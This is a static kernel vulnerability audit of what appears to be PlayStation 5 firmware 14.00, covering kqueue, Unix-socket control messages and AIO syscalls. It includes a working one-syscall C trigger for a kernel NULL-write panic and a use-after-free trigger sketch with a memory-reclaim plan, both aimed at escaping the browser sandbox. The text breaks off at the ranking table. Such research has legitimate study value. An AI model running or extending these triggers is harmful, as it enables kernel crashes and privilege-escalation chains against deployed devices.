# Fresh-surface audit — kqueue/kevent, sendmsg/recvmsg/socketpair, control-mbuf/SCM_RIGHTS, leftover AIO

**Target:** `dump/kernel_1400/kernel_1400.elf` (14.00, Sep 9 2026), `dump/sysent_1400.csv`.
**Method:** static only. Ghidra program `kernel_1400.elf`, project `1400 Reverse Kernal`
(`dump/tmp_audit/proj`), script `dump/tmp_audit/DecompList.java`; every load-bearing
claim below was re-read from `objdump -D -b binary -m i386:x86-64` on byte slices
(`file offset = VA - 0xffffffff80210000 + 0x10000`). FreeBSD sources are `releng/11.4`
unless stated otherwise (downloaded into `research/.tmp_decomp/`).
**No source files were modified and nothing was committed.**

Legend: **[C]** = confirmed by disassembly and/or matching upstream source;
**[H]** = hypothesis/inference. A "confirmed negative" is a surface that was checked
and found *not* vulnerable.

---

## 0. TL;DR

1. **[C] New deterministic kernel NULL-page write in `uipc_send()`'s inlined
   `unp_internalize()`.** A `sendmsg(2)` on an `AF_UNIX` socket whose control
   buffer contains an **empty `SCM_RIGHTS` cmsg followed by any second cmsg**
   leaves the internal control-chain cursor `NULL`; the second cmsg then stores
   an mbuf pointer through it. On the retail configuration (`map_at_zero = 0`,
   page 0 unmapped) this is a reliable kernel panic. It is one syscall, no
   race, no heap grooming. The upstream guard `if (*controlp != NULL)` exists
   in `releng/12.1` and later but is **absent in `releng/11.4`/`stable/11`**,
   and absent from this image. This is *not* CVE-2019-5607 and is not described
   in any existing file under `research/`.
2. **[C] CVE-2019-5607 (SCM_RIGHTS `f_count` leak) is patched in this build.**
   The partial-internalization cleanup, the `unp_freerights()` calls on every
   `unp_externalize()` failure path, and the deferred-`fdrop` machinery are all
   present. The build even carries the stronger `cmsg_len >= CMSG_SPACE(0)`
   check (16) that 11.4 does not have. No sub-2³² leak was found.
3. **[H] Sony custom `EVFILT` `-15` (`"kq hrt"`) timer filter.** A previously
   unlisted Sony extension in `sysfilt_ops` (filters down to −33). Its detach
   path cancels an embedded `timeout_task` and then frees the hook/knote
   **without the synchronous drain** used by the stock `EVFILT_TIMER`
   (`callout_drain`). This is the most interesting *exploit-shaped* lead from
   this pass: a queued/running expiry task can touch a freed knote/hook. It is
   a hypothesis until the cancel primitive is proven non-draining at runtime.
4. **[C] Explicit negatives** (details §7): kevent count/size math is exact;
   kqueue_register is a faithful 11.4 implementation; `kqueue_close()` does
   `seldrain()`; the old `kqueueex` `cr_ref` leak is fixed; `socketpair()`
   closes both fds when its `copyout` faults; `pdfork` is **absent** from the
   14.00 syscall table, so CVE-2026-45251 (procdesc/selinfo UAF) is dead here;
   AIO 661/665/668 remain no-op stubs and 662/663 are the already-dead
   Relapse/Prolapse paths.

Ranked at §8.

---

## 1. Addresses verified in this pass

| Thing | VA |
|---|---|
| `sys_recvmsg` (27/0x1b) | `0xffffffff8073b310` |
| `sys_sendmsg` (28/0x1c) | `0xffffffff8073ab10` |
| `sys_recvfrom` (29/0x1d) | `0xffffffff8073b200` |
| `sys_sendto` (133/0x85) | `0xffffffff8073a480` |
| `sys_socketpair` (135/0x87) | `0xffffffff8073a080` |
| `sys_kqueue` (362/0x16a) | `0xffffffff8051b230` |
| `sys_kevent` (363/0x16b) | `0xffffffff8051b830` |
| `sys_kqueueex` (141/0x8d) | `0xffffffff8051b4c0` |
| `kern_sendit` | `0xffffffff8073a500` |
| `kern_recvit` | `0xffffffff8073abd0` |
| `copyiniov` | `0xffffffff8098ff70` |
| `uipc_send` (**inlines `unp_internalize`**) | `0xffffffff80b9bbb0` |
| `unp_externalize` | `0xffffffff80b99e70` |
| `unp_dispose` | `0xffffffff80b9a1d0` |
| `unp_gc` | `0xffffffff80b9a300` |
| `unp_attach` | `0xffffffff80b9afa0` |
| `unp_connect2` | `0xffffffff80b9d650` |
| `unp_addsockcred` | `0xffffffff80b9d710` |
| `kqueue_register` | `0xffffffff8051a8b0` |
| `kqueue_scan` | `0xffffffff8051db50` |
| `kqueue_close` | `0xffffffff8051d5c0` |
| `kevent_copyin` / `kevent_copyout` | `0xffffffff8051bde0` / `0xffffffff8051bd80` |
| `sysfilt_ops[]` (34 entries, 0x10 each) | `0xffffffff81cd98d0` |
| `M_FILECAPS` malloc type (`ks_shortdesc` @+0x10) | `0xffffffff82445af0` |
| `"filecaps"` string | `0xffffffff815b38d2` |
| `security.bsd.map_at_zero` variable (BSS, initial 0) | `0xffffffff83b5b758` |
| `seldrain`-style walk | `0xffffffff806f7970` → `0xffffffff806f7980` |
| Sony `EVFILT -15` filterops | `0xffffffff81cd9bd0` |
| ↳ attach / detach / event | `0xffffffff8051f790` / `0xffffffff8051f8c0` / `0xffffffff8051f950` |
| ↳ timeout task fn / expiry task fn | `0xffffffff8051f960` / `0xffffffff8051f980` |
| stock `EVFILT_TIMER` attach / detach | `0xffffffff8051eda0` / `0xffffffff8051f0b0` |
| stock `callout_drain` helper | `0xffffffff80dc3810` |
| Sony timer cancel helper (hrt detach) | `0xffffffff80cece10` |
| Sony timer schedule helper | `0xffffffff80cecc50` |
| `taskqueue_enqueue` | `0xffffffff806f3410` |
| `get_aio_debug_request_info` (727) | `0xffffffff805bb980` |

Decompiled C for all of the above is in `dump/tmp_audit/out/`. `aio_submit`
(661), `aio_get_data` (665) and `aio_create` (668) are literally
`thunk_FUN_8076aa20(td, 0)` (no-op stub), matching
`research/audit_sony_buffers.md`.

---

## 2. The find: empty `SCM_RIGHTS` leaves a NULL control-chain cursor

### 2.1 Code

`uipc_send()` is at `0x80b9bbb0` and contains a fully inlined
`unp_internalize()`. The relevant blocks:

```
80b9bc15  mov  eax,[rdi+0x18]          ; control->m_len  (clen)
80b9bc20  mov  r13,[rdi+0x10]          ; control->m_data (first cmsghdr)
80b9bc31  lea  r14,[rbp-0x48]          ; &local_control_head
80b9bc44  mov  [rbp-0x30],r14          ; controlp = &head
80b9bc48  mov  r14d,0x16               ; EINVAL
80b9bc4e  cmp  eax,0xc                 ; clen >= sizeof(cmsghdr)
80b9bc57  cmp  dword [r13+0x4],0xffff  ; cmsg_level == SOL_SOCKET
80b9bc65  mov  ecx,[r13]               ; cmsg_len
80b9bc69  cmp  ecx,0x10                ; cmsg_len >= CMSG_SPACE(0)  <-- note: 16, not 12
80b9bc72  cmp  ecx,edi                 ; cmsg_len <= clen
80b9bc7c  mov  eax,[r13+0x8]; dec eax; cmp eax,3   ; cmsg_type in 1..4
...
80b9bc9f  test cl,3                    ; SCM_RIGHTS: cmsg_len % 4 == 0
80b9bca8  mov  r14,[rbp-0x30]          ; controlp
80b9bcac  test r15d,r15d               ; r15 = cmsg_len - 16  (fd bytes)
80b9bcaf  je   80b9bfcd                ; if EMPTY -> skip all allocation
...
80b9bfa7  mov  r14,[rbp-0x30]          ; (SCM_TIMESTAMP path)
80b9bfab  mov  [r14],rax               ; *controlp = new_mbuf
80b9bfcd  ...                          ; loop tail
80b9bffa  mov  r14,[r14]               ; controlp = *controlp   <-- unconditional
```

FreeBSD `releng/11.4` has exactly the same structure
(`sys/kern/uipc_usrreq.c:1992` `if (oldfds == 0) break;`, then
`:2096` `controlp = &(*controlp)->m_next;`). `releng/12.1` changed the tail to

```c
if (*controlp != NULL)
        controlp = &(*controlp)->m_next;      /* uu_releng_12_1.c:2321 */
```

and `12.1`+ therefore do not have the bug. `releng/12.0` and every 11.x
branch (including `stable/11`, `11.4`) still have the unguarded form.

### 2.2 Why it is a NULL write

On the first iteration `controlp == &local_control_head` and
`local_control_head == NULL` (set at `0x80b9bc18`). If the first cmsg is
`SCM_RIGHTS` with `cmsg_len == 16` (zero fds), the `je` at `0x80b9bcaf` skips
the allocation, so the slot is never written. The tail then executes
`controlp = *controlp` = `NULL`. The second iteration stores the new mbuf
pointer with `mov [controlp], rax` (SCM_RIGHTS path `0x80b9bd4c`,
`SCM_CREDS` `0x80b9bea2`, `SCM_BINTIME` `0x80b9bf67`, `SCM_TIMESTAMP`
`0x80b9bfab`) — i.e. a supervisor-mode store to virtual address `0x0` (offset 0
of the fake `m_next`).

With the retail setting page 0 is not mapped: the variable
`map_at_zero` is at `0xffffffff83b5b758`, in **BSS** (initialiser 0, same as
upstream `static int map_at_zero = 0;` in `kern_exec.c`), so the fault cannot
be recovered and becomes a kernel panic. If a bootloader tunable
(`security.bsd.map_at_zero=1`) ever enabled mapping page 0, the same bug
instead leaks a kernel mbuf pointer into the attacker's page 0 and leaves the
rights chain orphaned (an `f_count` leak); either way it is a real defect.

### 2.3 Minimal trigger (no race, one syscall)

```c
int sv[2];
socketpair(AF_UNIX, SOCK_DGRAM, 0, sv);        /* confirmed in sandbox */

unsigned char ctl[32];
/* cmsg #1: empty SCM_RIGHTS (cmsg_len 16, no data) */
*(uint32_t*)(ctl+ 0) = 16;          /* cmsg_len  */
*(uint32_t*)(ctl+ 4) = 0xffff;      /* SOL_SOCKET */
*(uint32_t*)(ctl+ 8) = 1;           /* SCM_RIGHTS */
/* cmsg #2: any accepted type, e.g. SCM_TIMESTAMP */
*(uint32_t*)(ctl+16) = 16;
*(uint32_t*)(ctl+20) = 0xffff;
*(uint32_t*)(ctl+24) = 2;           /* SCM_TIMESTAMP */

struct iovec iov = { .iov_base = "A", .iov_len = 1 };
struct msghdr m = {
        .msg_iov = &iov, .msg_iovlen = 1,
        .msg_control = ctl, .msg_controllen = sizeof(ctl),
};
sendmsg(sv[0], &m, 0);              /* kernel writes mbuf* to VA 0 -> panic */
```

* `msg_controllen` 32 passes `sendit()`'s `[sizeof(cmsghdr)=12, MCLBYTES=0x800]`
  window (`kern_sendit` check at `0x8073a4xx`; see §4.1), and `sockargs()`
  copies it into one `MT_CONTROL` mbuf.
* The second cmsg only has to be type 1..4; use `SCM_TIMESTAMP` (2) to hit the
  store at `0x80b9bfab`.
* Both cmsgs use `cmsg_len = CMSG_LEN(0) = 16`; note the PS5 build *rejects*
  `cmsg_len` 12..15 (see §5.2), so do **not** try the 11.4 datalen-underflow
  shape.

### 2.4 Reachability / gates

| Gate | Status |
|---|---|
| `socketpair(AF_UNIX, SOCK_DGRAM/STREAM)` | confirmed, fds 8,9 (`PHASE1_REPORT.md`) |
| `sendmsg(2)` (28) from WebContent | confirmed by the parent session; handler is ungated |
| cred bit-62 (`0x80810f20`) | **not used** in `sendmsg`/`uipc_send` |
| authid equality checks (`0x80810f*`) | **not used** |
| fd rights | `fget` with `CAP_SEND`/`CAP_CONNECT` on the self-created socket; no extra right |
| syscall filter | 28 is allowed per parent session |

**Verdict:** [C] deterministic kernel NULL-page write → panic / sandbox DoS;
leak only if page 0 is mappable. Not a controlled write.

---

## 3. `EVFILT -15` — the Sony `"kq hrt"` timer filter [H]

### 3.1 Discovery

`sysfilt_ops[]` at `0xffffffff81cd98d0` has **34** entries, so the filter range
check in `kqueue_register` (`filter-1 >= 0xffffffde` unsigned, instruction
`0x8051a8f6..0x8051a900`) accepts filter values **−33..0**. (FreeBSD 11.4 has
`EVFILT_SYSCOUNT = 12`.) Entries 0..14 are populated; 15..33 are NULL and fall
back to `null_filtops` via `kqueue_fo_find`. Entry 14 (filter **−15**) is a real
Sony filter whose detach log tag is `"kq hrt"`:

| | |
|---|---|
| filterops | `0xffffffff81cd9bd0` (`isfd=0`, nolock) |
| attach | `0xffffffff8051f790` |
| detach | `0xffffffff8051f8c0` |
| event | `0xffffffff8051f950` (`return kn_data != 0`) |
| timeout task enqueue (callout fn) | `0xffffffff8051f960` → `taskqueue_enqueue(taskqueue, &hook->task)` |
| expiry task fn | `0xffffffff8051f980` |

### 3.2 Attach

`0x8051f790` reads `kn_sdata` (`kn+0x58`, which is user `kevent.data`) as a
**user pointer** and `copyin`s 16 bytes (timespec):

```
copyin(kn->kn_sdata, &ts, 16);      if (tv_sec >= 100) return EINVAL;
hook = malloc(0x68, M_KQUEUE, M_WAITOK|M_ZERO);
hook->callout_fn = ...; hook->mode = 1 or 2; hook->task.ta_func = 0x8051f980;
hook->task.ta_context = kn;  kn->kn_hook = hook;
schedule_timeout(hook, &ts);        /* 0x80cecc50 */
```

The `copyin` is from a user pointer, so it cannot read kernel memory; no
issue there.

### 3.3 Detach — why it looks wrong

```
0x8051f8c0:
  hook = kn->kn_hook;                       /* kn+0x70 */
  lock(kn->kn_kq->kq_lock);
  r = sony_timer_cancel(hook);              /* 0x80cece10, no sleep */
  if (r != 0) log("kq hrt", ...);
  kn->kn_status |= KN_DETACHED;
  unlock;
  free(hook, M_KQUEUE);
```

Compare the **stock** `EVFILT_TIMER` detach at `0x8051f0b0`: it calls
`0x80dc3810(hook, 1, 0)` — the full FreeBSD `_callout_stop_safe(..., drain=1)`
with the `"codrain"` sleep-queue wait — before freeing. The hrt detach calls a
*different* helper, `0x80cece10`, which has no sleep/wakeup and returns a status
bit; the code logs when that status is nonzero and frees anyway. The expiry
path `0x8051f980` reads `kn->kn_kq` and `kn->kn_hook` and then locks the kq and
activates the knote.

If `0x80cece10` is `taskqueue_cancel_timeout()` semantics (cancel, return
`EBUSY` if the task is already running/queued), then the log-and-free is a
use-after-free of (a) the 0x68 hook and (b) the knote, both of which are
reclaimable. If it is a Sony drain-equivalent, the code is merely ugly.

### 3.4 Trigger sketch (hypothesis; needs one runtime confirmation)

```c
struct timespec ts = { 0, 1000000 };            /* 1 ms */
struct kevent ch = { .ident = 0x4141, .filter = -15,
                     .flags = EV_ADD, .data = (uintptr_t)&ts };
kevent(kq, &ch, 1, NULL, 0, NULL);              /* arm */
/* let the 1 ms timer expire so the task is queued/executing, then: */
ch.flags = EV_DELETE;
kevent(kq, &ch, 1, NULL, 0, NULL);              /* detach + free hook/kn */
/* or close(kq) */
```

Reclaim candidates: the 0x68 hook and the 0x? knote come from `M_KQUEUE`/UMA;
`SCM_RIGHTS` allocations (`filedescent[2]` = 0x60, `[3]` = 0x90) are the same
size class and are already a confirmed primitive from `sendmsg`. A worker-thread
delay (flood the taskqueue with other hrt timers) widens the window.

### 3.5 Caveats

* `0x80cece10` is not `callout_drain`; it manipulates a global timer wheel
  (`0xffffffff83f01670`) that the stock timer path does not use. The exact
  cancel-vs-drain semantics were not provable statically.
* `kevent` (363) is unprobed from the sandbox. If the syscall is filtered, the
  whole path is unreachable. This is the first thing to test.
* `filter = -15` is not exposed by libkernel, but the raw syscall ABI accepts
  it; the handler only checks the range.

**Verdict:** [H] medium-confidence UAF with a reachable reclaim path; highest
upside of this pass, but do not build a chain on it before confirming that
`kevent(kq, {filter=-15, EV_ADD, data=&ts})` returns 0 and that
`0x80cece10` fails to wait.

---

## 4. sendmsg / recvmsg / sendto / recvfrom

### 4.1 `sys_sendmsg` (28) and `kern_sendit`

`0x8073ab10` is exactly the 11.4 code:

```c
copyin(uap->msg, &msg, sizeof(msg));                 /* 0x30 */
copyiniov(msg.msg_iov, msg.msg_iovlen, &iov, EMSGSIZE);
msg.msg_iov = iov;
kern_sendit(td, uap->s, &msg, uap->flags, NULL, UIO_USERSPACE);
free(iov, M_IOV);
```

`copyiniov` is `0x8098ff70`: rejects `iovcnt > 1024`, allocates
`iovcnt * sizeof(struct iovec)` (16 bytes each) and copyins the array — correct.

`kern_sendit` (`0x8073a500`):

* `msg_name`: `msg_namelen > 0xff` → error (`0x3f`), then `sockargs`-style
  copyin of `namelen` bytes.
* control: accepted only for `msg_controllen ∈ [0x0c, 0x800]` (lower bound is
  `sizeof(struct cmsghdr)`, upper bound `MCLBYTES`), then one `MT_CONTROL`
  mbuf is allocated and copyin'd; `m_len = controllen`.
* iovec total is summed in 64-bit with an overflow check (`local_68 < 0` →
  `EINVAL`).
* the only "interesting" extra is the KTRACE `cloneuio()` gate
  (`0x80d2d230` == 4 and `proc+0x338 & 0x10` and `!(td+0xec & 4)`), which calls
  a helper that is 0xCC padding (`0xffffffff8023f030`) — i.e. compiled-out
  ktrace hooks. The gate is a global boot/debug mode plus per-process trace
  flags, not something the task list can set. Note it, but do not chase it.

**No new bug.** The wrapper is faithful and all lengths are bounded.

### 4.2 `sys_recvmsg` (27) / `sys_recvfrom` (29) / `sys_sendto` (133)

* `recvmsg`: `copyin` 0x30 msghdr, `copyiniov`, rejects
  `flags & MSG_CMSG_COMPAT` (0x400000) with `EINVAL`, calls `recvit`, then
  `copyout` of the updated msghdr. Matches 11.4.
* `recvit` (`0x8073abd0`): sums iovecs (64-bit, overflow-checked), calls
  `soreceive`, bounds `msg_namelen` copyout by `fromsa->sa_len`, and copies
  control out mbuf-by-mbuf while `len >= m->m_len`, setting `MSG_CTRUNC` on
  the remainder. This is the upstream loop; no kernel-write primitive.
* `recvfrom`: copies a 4-byte address length in and back out, calls `recvit`.
  `sendto`: builds a one-iovec msghdr and calls `kern_sendit` directly (no
  control). Both are thin and correct.

**Explicit negative:** the `recvmsg`/`sendmsg` msghdr and iovec surfaces are
clean; the control-buffer length checks are the ones in §4.1 and §5.

---

## 5. Control mbufs, `unp_internalize`, `unp_externalize`, SCM_RIGHTS

### 5.1 Where the code is

`unp_internalize` is not a separate function in this build: it is inlined into
`uipc_send` at `0x80b9bbb0` (the only caller). The export side is a standalone
`unp_externalize` at `0x80b99e70`. `unp_dispose` (`0x80b9a1d0`) and `unp_gc`
(`0x80b9a300`) both walk the internal chain and recognise the internal
`SCM_RIGHTS` cmsg by `cmsg_level == 0xffff && cmsg_type == 1`, with
`nfds = (cmsg_len - 16) >> 3`, matching `unp_freerights()`.

`M_FILECAPS` is the type at `0xffffffff82445af0`; the internal per-fd array is
`malloc(nfds * 0x30, M_FILECAPS, M_WAITOK)` (PS5 `sizeof(struct filedescent)`
= 0x30), and the internal cmsg is `sbcreatecontrol(..., nfds * 8, SCM_RIGHTS,
SOL_SOCKET)`.

### 5.2 Checks that are present (and one that is stronger than 11.4)

At `0x80b9bc4e..0x80b9bc85`:

```
clen >= 12                       (sizeof(struct cmsghdr))
cmsg_level == 0xffff             (SOL_SOCKET)
cmsg_len >= 0x10                 (CMSG_SPACE(0) = 16)  <-- stronger than 11.4's <12
cmsg_len <= clen
cmsg_type - 1 <= 3               (types 1..4 only; types 5/6 rejected)
```

The `< 0x10` check closes the 11.4 `datalen = cmsg_len - 16` underflow for
`cmsg_len ∈ [12,15]` (which upstream only fixed later/elsewhere). This is worth
recording: Sony has patched part of this area.

For `SCM_RIGHTS` (`0x80b9bc9f`): `cmsg_len & 3 == 0`, `nfds =
(cmsg_len-16)/4`; `nfds == 0` is allowed and is the trigger in §2. With the
`sendit` cap of `msg_controllen ≤ 0x800`, `nfds ≤ 508`, so the `nfds*0x30`
allocation cannot overflow.

### 5.3 fd validation and `CVE-2019-5607`

Both passes (validate every fd, then fill `filedescent` pointers and
`filecaps_copy` + `fhold`) run under `FILEDESC_SLOCK`, so the classic
validate-then-use fd race is closed. Every failure path after the chain has
started goes through the cleanup at `0x80b9c207`, which walks the internal
chain and calls `unp_freerights(data, (cmsg_len-16)>>3)` for every SCM_RIGHTS
cmsg, then frees the original control and the new chain. This is exactly the
SA-19:17 (`CVE-2019-5607`) fix. The deferred-`fdrop`
(`unp_discard` → `unp_defer_task`) machinery is present as well.

**Verdict [C]:** the known `f_count` leak is patched; no *sub-2³²* leak was
found on the send side.

### 5.4 `unp_externalize` (receive side)

`0x80b99e70` matches 11.4:

* for each internal `SCM_RIGHTS` cmsg: `nfds = (cmsg_len-16)>>3`;
  `nfds == 0` → skip (no chain advance), otherwise
  `sbcreatecontrol(NULL, nfds*4, SCM_RIGHTS, SOL_SOCKET)`, `fdallocn()`, then
  `_finstall()` and `unp_externalize_fp()` (drop `unp_msgcount`, `unp_rights`),
  then `free(fdep[0], M_FILECAPS)`.
* on `fdallocn()` failure: `unp_freerights()`, `m_freem(*controlp)`,
  `*controlp = NULL`, error `EMSGSIZE`.
* on `sbcreatecontrol()` failure: `unp_freerights()`, error `E2BIG`.
* the chain advance is inside each success path only (same as 11.4's
  `controlp = ...` placement), so the §2 NULL-cursor shape does **not** exist
  on the receive side.
* non-rights cmsgs are copied with their internal `cmsg_len`; no user length
  is trusted.

**Verdict [C]:** no refcount leak/UAF found; `SCM_RIGHTS` receive is patched.

---

## 6. kqueue / kevent / kqueueex

### 6.1 `sys_kevent` (363) — count and batch math [C]

`0x8051b830` is the 11.4 `sys_kevent`:

* `timeout`: optional `copyin` of 16 bytes (timespec); validation is deferred
  to `kqueue_scan`, as upstream.
* rights: `fget(td, fd, CAP_KQUEUE_CHANGE if nchanges>0, CAP_KQUEUE_EVENT if
  nevents>0)`, then `fp->f_type == DTYPE_KQUEUE (5)`.
* `nchanges`/`nevents` are `u32` at uap offsets +0x10/+0x20; `nchanges` is used
  as a **signed** `int` for the `>0` test, so negative values skip the change
  loop (as upstream). The per-iteration `n = min(nchanges, 8)` uses the u32;
  `uVar9 = nchanges - n; while (uVar9 != 0 && n <= nchanges)`.
* the changelist is copied in batches of 8 into a stack `struct kevent[8]`
  (`0x100` bytes at `rbp-0x138`, ending exactly at the canary at
  `rbp-0x38`). `kevent_copyin` (`0x8051bde0`) does `copyin(uap->changelist,
  keva, n*0x20)` and advances `changelist` on success; `kevent_copyout`
  (`0x8051bd80`) symmetrically advances `uap->eventlist`.
* error receipts: `if (error || kevp->flags & EV_RECEIPT)` and `nevents != 0`
  → `flags = EV_ERROR (0x4000)`, `data = error`, copyout one event,
  `nevents--`, `nerrors++`; exactly upstream.
* after the change loop: `nerrors` returned via `td_retval[0]` if nonzero,
  otherwise `kqueue_scan(kq, nevents, k_ops, timeout, keva, td)`.
* the only Sony additions are the two KTRACE `ktrstructarray` hooks (same
  `0x80d2d230`/0xCC-stub gate as §4.1); the gate is not task-list settable.

**No integer overflow in `n * sizeof(kevent)`**: `n ≤ 8`, `8*0x20 = 0x100`,
matches the stack allocation exactly.

### 6.2 `kqueue_register` (362/363 common path) [C]

`0x8051a8b0` is a faithful 11.4 implementation:

* rejects `(flags & (EV_ENABLE|EV_DISABLE)) == both` → `EINVAL`;
* filter range `(filter-1) >= 0xffffffde` unsigned ⇒ `filter ∈ [-33, 0]`;
  `fops = kqueue_fo_find(filter)` (only ≤ 0; positive filter numbers are
  invalid in FreeBSD's negative-filter scheme);
* `f_isfd` → `fget(kev->ident, CAP_EVENT)`; `EV_ADD` + `kqueue_expand`;
* self-attach to the same kqueue (`fp->f_data == kq`) → `EINVAL`;
* `KN_INFLUX` / `KQ_FLUXWAIT` wait loops, `f_attach` called with the kq lock
  dropped (sleepable), `knote_attach`/`knote_drop`, `EV_CLEAR`/`EV_ONESHOT`
  handling, `fdrop` of the target fd — all present.

**No missing bounds check**: `kq_knlist[ident]` is guarded by
`ident < kq_knlistsize`; the hash lookup is by `KN_HASH(ident, mask)`; the
`kn_kevent` copy is fixed-size.

### 6.3 `kqueue_scan` (0x8051db50) [C]

Matches 11.4 `kqueue_scan(kq, maxevents, k_ops, timeout, keva, td)`:

* the 8-event batch is written into `keva` and copied out with
  `k_ops->k_copyout` when `i == 8` or at the end for the remainder;
  `maxevents` is a signed `int` and decremented per returned event;
* the timeout conversion (`p_...` timespec → absolute sbinuptime) has the
  overflow/saturation branches;
* `EV_DROP`/`EV_ONESHOT`/`EV_CLEAR`/`EV_DISABLE` and `kn_fop->f_event` /
  `f_touch` paths mirror upstream;
* no user count indexes a kernel array; `keva` is the 8-entry stack array from
  `sys_kevent`.

**No new bug found.**

### 6.4 `kqueue_close` (0x8051d5c0) [C]

`kqueue_drain`-equivalent: set `KQ_CLOSING`, wait for `kq_refcnt == 1`, walk
`kq_knlist` and `kq_knhash`, detach/drop each knote with the kq lock dropped,
wait for `KQ_TASKSCHED`, and call `seldrain(&kq->kq_sel)` (the
`0x806f7970` → `0x806f7980` walk that unlinks and frees every `selfd` in
`si_tdlist`) before `knlist_destroy`/`mtx_destroy`/`free(kq)`. This is the
pattern whose *absence* is CVE-2026-45251 (see §7.5); it is present here.
The Sony `kq+0x120` object is refcount-released (`0x807af530`) before the kq is
freed, and is only acquired after the fd is fully initialised, so there is no
obvious kq_create/close race.

### 6.5 `sys_kqueue` (362) / `kqueueex` (141) [C]

* `kqueue`: `malloc(0x128, M_KQUEUE, M_WAITOK|M_ZERO)`, `mtx_init`, list/cred
  init, `finit(fp, FREAD|FWRITE, DTYPE_SOCKET? no, DTYPE_KQUEUE=5, kq,
  &kqueueops)`, one `fdrop` of the extra `falloc` reference, then
  `td_retval[0] = fd`. The Sony block at `0x8051b3xx` optionally attaches an
  app object at `kq+0x120` (`0x807af4a0`); kqueue_close releases it.
* `kqueueex`: same, plus `copyinstr(name, kq+0xf8, 0x1f)` and
  `kq_state |= 0x20000`. On `copyinstr` failure it does `crfree`/`mtx_destroy`/
  `free(kq)`/`fdclose`/`fdrop`, i.e. the old ≤12.70 `cr_ref` leak
  ("Patience") is **fixed** in this image.

**Verdict [C]:** kqueue core is a faithful 11.4 plus two Sony additions; no
memory-safety bug found in the stock paths.

---

## 7. Explicit negatives

### 7.1 kevent array/count overflow
No. `n ≤ 8`, `n * 0x20 = 0x100` exactly fills the stack array; `nchanges` is
consumed in 8-event batches; `nevents` is only decremented when an event is
written back. No `size * count` multiplication is reachable with user counts.

### 7.2 `kqueue_register` filter-table index
No. The range check accepts only −33..0; the table index is `~filter` in
0..33; entries 15..33 map to `null_filtops`; `kqueue_fo_find` maintains the
per-filter refcount for the non-`nolock` entries (AIO/LIO) and releases it on
every exit path.

### 7.3 kqueue_close/seldrain
Present (`0x806f7970`), so no procdesc-style stale `selfd` UAF for kqueue.

### 7.4 `kqueueex` `cr_ref` leak
Fixed: the `copyinstr` error path calls `crfree` (`0x804b13d0`) before freeing
the kq. No 2³² leak.

### 7.5 CVE-2026-45251 (procdesc `selinfo` UAF) is unreachable
The public 2026 writeup says the missing-`seldrain()` pattern is in every
branch including `releng/11.4`. It requires `pdfork(2)`. The 14.00 syscall
table has **no `pdfork`** (FreeBSD's 548 is `batch_map` here); only
`pdkill` (519) and `pdgetpid` (520) remain, and they only operate on an
already-existing procdesc fd. No procdesc can be created from the sandbox, so
this otherwise-perfect LPE is dead on 14.00. (Worth one runtime probe only if a
Sony custom syscall is later found to create a procdesc.)

### 7.6 `socketpair` `SOCK_CLOEXEC` is dropped
`0x8073a0d4` does `type &= 0xcfffffff` (clears `SOCK_CLOEXEC|SOCK_NONBLOCK`)
and `0x8073a0e8..0x80f1` computes only `SOCK_NONBLOCK` (`(type>>27)&4`);
`falloc` is called with flags 0. So `SOCK_CLOEXEC` is silently ignored: the
returned fds are *not* close-on-exec. This is a hardening/semantics bug, not
memory corruption, and the sandbox has no `exec` in the working set. Record it
as a low-severity negative.

### 7.7 `socketpair` copyout failure
`sys_socketpair` (`0x8073a080`) calls `kern_close(td, fd)` for both fds when
`copyout(sv, 2*sizeof(int))` faults, matching 11.4. No fd leak/double-close.

### 7.8 `unp_internalize` `cmsg_len` underflow
Rejected: the PS5 build requires `cmsg_len >= 0x10` (16). 11.4 only required
12, so the 11.4 `datalen = cmsg_len - 16` underflow shape does not apply here.

### 7.9 CVE-2019-5607
Patched (cleanup on partial internalization, `unp_freerights` on externalize
failure, deferred `fdrop`). The only "leak" left is the 2³² `f_count` wrap
class, which is impractical and was already known.

### 7.10 KTRACE clone/`ktrgenio` stubs
The sendit/recvit/kevent code paths contain calls to `0xffffffff8023f030`,
which is a run of 0xCC (int3) padding — the KTRACE emit functions are compiled
out. They are gated by a global boot/debug mode (`0x80d2d230` compares
`0xffffffff81b1bb0c` to 4 or 5; the image initialises it to 1), plus
`proc+0x338 & 0x10` and `!(td+0xec & 4)`. Even if `ktrace(2)` (45) were
allowed, this is at most another panic, and the gate does not look
user-controllable from WebContent. Not a memory-safety lead.

---

## 8. AIO leftovers (661–670, 726–727)

| # | name | handler | verdict from this pass |
|---|---|---|---|
| 661 | `aio_submit` | `0x805b81c0` | **no-op stub** (`thunk_FUN_8076aa20(td,0)`) |
| 662 | `aio_multi_delete` | `0x805b81d0` → `0x805b81f0` | real; the Prolapse path, author-confirmed non-functional 14.00/14.10; not re-audited |
| 663 | `aio_multi_wait` | `0x805b8ac0` | real; Relapse root cause, patched in 14.00; dead |
| 664 | `aio_multi_poll` | `0x805b98d0` → `0x805b98f0` | real; `n ∈ [1,0x80]` (check `n-0x81 >= 0xffffff80`), `n*4` copyin/copyout, `n*0x18` optional debug array; lookups are id/index-bounded (`idx < *obj`), no obvious overflow. Not a lifetime audit. |
| 665 | `aio_get_data` | `0x805b9f50` | **no-op stub** |
| 666 | `aio_multi_cancel` | `0x805b9f60` → `0x805b9f80` | real; same `n ∈ [1,0x80]` cap, temp array only; no obvious free/double-free in the handler. Not a lifetime audit. |
| 668 | `aio_create` | `0x805b81b0` | **no-op stub** |
| 669 | `aio_submit_cmd` | `0x805ba950` | real; the `n ∈ [1,0x80]` cap makes the 32-bit `n*0x58`/`n*0x28` multiplies safe (already documented) |
| 670 | `aio_init` | `0x805bb1c0` | real; fixed 0x3c copyin, range-checked fields (already documented) |
| 726 | `get_aio_debug_submit_info` | `0x805bb640` | no function in the Ghidra DB; not re-audited |
| 727 | `get_aio_debug_request_info` | `0x805bb980` | real; still copies 0x18-byte records (fields +0x0, +0x8 are 64-bit) from `ctx+0x10 + idx*0x28`, but now compares the request generation id: `if (uVar2 != (*(u32*)(req+4) \| (uVar2 & 0xffff0000)))` skip. That is the 14.00 generation-ID fix. Prior research says the Relapse leak is dead; the copyout itself is still present for a *live, id-matching* request, so a cheap runtime probe (669 to create, 727 to read) is the only way to be sure. |

Notes:
* `aio_multi_poll`/`cancel` do not free request objects in the top-level
  handler, so a fresh double-free would have to come from the object-model
  helpers (`0x805a25f0` / `0x805a2620`), which are shared with the already-dead
  Relapse/Prolapse paths.
* `aio_submit`/`aio_create` being stubs means the public Relapse *creation*
  route is gone; `aio_submit_cmd` (669) is the remaining way to create
  requests, which is why 727 is worth one probe.

---

## 9. Ranked candidates

| Rank | Candidate | Type | Confidence | Reachability | Next step |
